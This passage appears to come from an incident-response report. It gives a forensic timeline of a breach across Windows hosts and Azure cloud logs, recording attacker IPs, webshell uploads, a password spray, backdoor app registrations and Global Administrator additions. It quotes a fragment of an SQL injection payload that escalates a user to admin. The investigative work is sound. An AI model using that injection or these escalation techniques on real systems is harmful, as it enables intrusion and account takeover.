| 12-06 23:57:16 | web01 | **[HOST]** last write in `CUS-777777\` (4,983 files, 19:36→23:57) | `evidence/windows_attacker_paths.txt` |
| 12-07 00:00:19–00:01:03 | dc01 | **[HOST]** Amcache `wsmprovhost.exe` 00:00:19 + Prefetch `WSMPROVHOST` 00:01:03 (final WinRM phase) | `evidence/windows_amcache.txt`, `evidence/prefetch_tools.txt` |
| 12-05→12-06 | ws02 | **[HOST]** `C:\Temp\loot\` grows to **33,044 files** (largest per-user browser/DPAPI loot set) | `evidence/windows_attacker_paths.txt` |
| (collection) | all 11 hosts | **[HOST]** No attacker services / scheduled tasks / Run keys / network listeners found (no durable persistence) | `evidence/windows_registry_persistence.txt`, `evidence/windows_kape_results.txt` |
| (collection) | dc01 | **[HOST]** **`.evtx` collection gap** (0 collected; compensated by agent-forwarded telemetry) | `evidence/windows_evtx_scan.txt` |

## Azure Logs timeline (cloud-side — Phase 10)

Newly-authorized `Azure Logs/` corpus. All rows are **[AZ]** (Azure/Entra/M365/Defender cloud source). Credential *values* withheld.

| Time (UTC) | Host / Entity | Event | Source / ref |
|---|---|---|---|
| 12-06 02:14:07 | KV `kv-mzc-ops-8dd530` | **Baseline** `SecretSet` by `cloudadmin@…` (legitimate) | `law-mizan-soc/AzureDiagnostics.jsonl` (AuditEvent L83345) |
| 12-06 15:44:36 | `stmizanbackups` | **Baseline** container `nightly/` created + 6 blobs placed (trusted/CLI path) | `law-mizan-soc/StorageBlobLogs.jsonl` |
| 12-06 **19:00–19:20** | `appgw-mizan` (WAF) | **[AZ]** WAF storm: **112,185 rule hits from `37.27.52.19`** (`Matched` 109k / `Detected` 3k); peak ≈44,000/min; `SQLI.conf`/`RCE.conf` | `law-mizan-soc/AGWFirewallLogs.jsonl` (F23) |
| 12-06 **19:02:59–19:03:19** | `appgw-mizan` (WAF) | **[AZ]** SQLi: `… UPDATE admin_users SET role='admin' WHERE username='support' …` | `law-mizan-soc/AGWFirewallLogs.jsonl` L1136/1145/1147 |
| 12-06 19:35–19:44 | web01 (KYC upload) | **[AZ]** tool/webshell uploads (SHA-256 logged): `x/y/r/g/s/e/sh/put/s1/r2.ASHX`, `mk.exe`=`61c0810a…`, `pp.exe`=`441cb057…`, `gp/sp/jp.exe` | `law-mizan-soc/MizanUpload_CL.jsonl`; `evidence/azure_uploads.txt` |
| 12-06 **19:23:35** | C2 → Entra | **[AZ]** password spray (`curl/7.88.1`, then `Python-urllib/3.12`) from `37.27.52.19`: `e.costa` 99×`50126` → **`50053` (locked)**; also `adm.r.cruz`/`cloudadmin`/`helpdesk.temp`/`r.cruz` | `defender-xdr/hunting/EntraIdSignInEvents.jsonl` L10411; `evidence/azure_entra_recon.txt` |
| 12-06 19:39:46 | C2 (`135.116.68.125`) | **[AZ]** Key Vault `SecretGet` **`app-mizanpay-db`** with web01 MI appid `679f75ab` | `law-mizan-soc/AzureDiagnostics.jsonl` L127303-127305 |
| 12-06 **19:43:33** | Azure control plane | **[AZ]** first attacker **RunCommand** on web01 by SP `MizanPay-Deploy` (`782c556c`) from `37.27.52.19` | `AzureActivity.jsonl` L425; `evidence/azure_runcommand.txt` |
| 12-06 **20:00:46–48** | `stmizanbackups` | **[AZ]** C2 (`37.27.52.19`) pulls **exactly six backup blobs** via SAS (`sp=rwlac`) | `law-mizan-soc/StorageBlobLogs.jsonl` L159257-159262 |
| 12-06 20:55–21:00 | C2 → Graph | **[AZ]** Graph-API recon from `37.27.52.19`: `applications`/`servicePrincipals`/`directoryRoles`+members/`estimateAccess` (403→200) | `defender-xdr/hunting/GraphAPIAuditEvents.jsonl`; `evidence/azure_entra_recon.txt` |
| 12-06 **20:59:48** | Entra | **[AZ]** `helpdesk.temp` creates backdoor app **`pentest-i200-test`** (`89be0609…`), then `addPass` (20:59:57) + SP (20:59:58) | `entra-mizan/directoryAudits.jsonl` L511-513; `GraphAPIAuditEvents` L39425 |
| 12-06 **23:01:36** | Entra | **[AZ]** `adm.r.cruz` adds **`Helpdesk Temp` to Global Administrator outside PIM** | `entra-mizan/directoryAudits.jsonl` L392/418 |
| 12-06 **23:22:02 / 23:24:43** | Entra | **[AZ]** `adm.r.cruz` adds a credential to **`SIM-Vendor Cloud Backup Connector`** (`addPass` 403→200) | `entra-mizan/directoryAudits.jsonl` L388-390/397 |
| 12-06 **23:22:58** | Entra | **[AZ]** `adm.r.cruz` adds **`Renzon Cruz (admin)` to Global Administrator outside PIM** | `entra-mizan/directoryAudits.jsonl` L765 |
| 12-06 23:56:57–23:57:59 | fs01 → Entra | **[AZ]** `cloudadmin` ROPC attempts (`Welcome1!`) **all fail `50126`** — ROPC theft CONTRADICTED | `entra-mizan/signIns-interactiveUser.jsonl`; F21 correction |
| 12-07 02:11–03:20 | ws01–ws07 | **[AZ/B]** benign IR: `elastic-otel-collector.exe` → `es.agentic-ir.com` (`191.215.36.104`) | `defender-xdr/hunting/DeviceNetworkEvents.jsonl` |
| 12-07 07:29–07:34 | `cloudadmin` | **[AZ]** legitimate recovery/collection activity (Azure CLI → Storage/RM from `5.30.164.213`) | `entra-mizan/signIns-nonInteractiveUser.jsonl` |
